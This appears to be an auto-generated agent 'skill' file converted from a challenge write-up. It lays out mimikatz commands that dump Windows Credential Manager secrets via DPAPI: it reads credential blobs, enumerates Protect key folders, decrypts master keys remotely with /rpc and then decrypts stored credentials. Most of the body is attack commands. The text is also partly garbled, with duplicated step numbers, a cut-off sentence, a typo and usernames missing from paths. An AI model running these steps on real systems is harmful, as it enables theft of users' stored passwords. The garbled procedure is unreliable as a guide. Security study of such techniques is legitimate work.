---
id: challenge-dumping-credentials-from-windows-vault-f64cc1
name: dumping credentials from windows vault
description: We can retrieve the guidMasterKey value that is used for the next section.
category: pwn
triggers: [dumping credentials from windows vault, general, unknown, dumping, credentials, windows, vault]
tools: []
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-exploit-notes-2a9943af2c22
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# dumping credentials from windows vault

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-2a9943af2c22.json` (`TECH-B25775E7833714CA`)
**Source validation:** `imported`

## When to use

- dumping credentials from windows vault
- general
- Unknown

## Steps

### 1. 2. Dump Credential Information

We can retrieve the guidMasterKey value that is used for the next section.

```bash
mimikatz # dpapi::cred /in:C:\Users\\AppData\Roaming\Microsoft\Credentials\123ABC...
# or
mimikatz # dpapi::cred /in:C:\Users\\AppData\Local\Microsoft\Credentials\123ABC...
```

### 2. 3. Decrypt MasterKey

The DPAPI keys are stored under %APPDATA%\Microsofr\Protect\ or %LOCALAPPDATA%\Microsoft\Protect\ folder. These keys are used for encrypting Now decrypt the master keys: We can get the key value that is the decrypted Master Key.

```bash
# Under %APPDATA%
Get-ChildItem C:\Users\\AppData\Roaming\Microsoft\Protect\
Get-ChildItem -Hidden C:\Users\\AppData\Roaming\Microsoft\Protect\
dir C:\Users\\AppData\Roaming\Microsoft\Protect\
Get-ChildItem C:\Users\\AppData\Roaming\Microsoft\Protect\{SID}\
Get-ChildItem -Hidden C:\Users\\AppData\Roaming\Microsoft\Protect\{SID}\
dir C:\Users\\AppData\Roaming\Microsoft\Protect\{SID}\

# Under %LOCALAPPDATA%
Get-ChildItem C:\Users\\AppData\Local\Microsoft\Protect\
Get-ChildItem -Hidden C:\Users\\AppData\Local\Microsoft\Protect\
dir C:\Users\\AppData\Local\Microsoft\Protect\
Get-ChildItem C:\Users\\AppData\Local\Microsoft\Protect\{SID}\
Get-ChildItem -Hidden C:\Users\\AppData\Local\Microsoft\Protect\{SID}\
dir  C:\Users\\AppData\Local\Microsoft\Protect\{SID}\
```

### 3. 3. Decrypt MasterKey (command 2)

The DPAPI keys are stored under %APPDATA%\Microsofr\Protect\ or %LOCALAPPDATA%\Microsoft\Protect\ folder. These keys are used for encrypting Now decrypt the master keys: We can get the key value that is the decrypted Master Key.

```bash
# /rpc: Remotely decrypt the MasterKey
mimikatz # dpapi::masterkey /in:C:\Users\\AppData\Roaming\Microsoft\Protect\{SID}\{STRING} /rpc
```

### 4. 4. Dump Credentials

We can dump credentials using the collected Credential value and decrypted Master Key (domainkey).

```bash
# Specify '/::'
mimikatz # dpapi::cred /in:C:\Users\\AppData\Local\Microsoft\Credentials\123ABC... /01234567-890abcde...::abcdef...
```

## Placeholders to review

`APPDATA`, `SID`, `LOCALAPPDATA`, `STRING`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
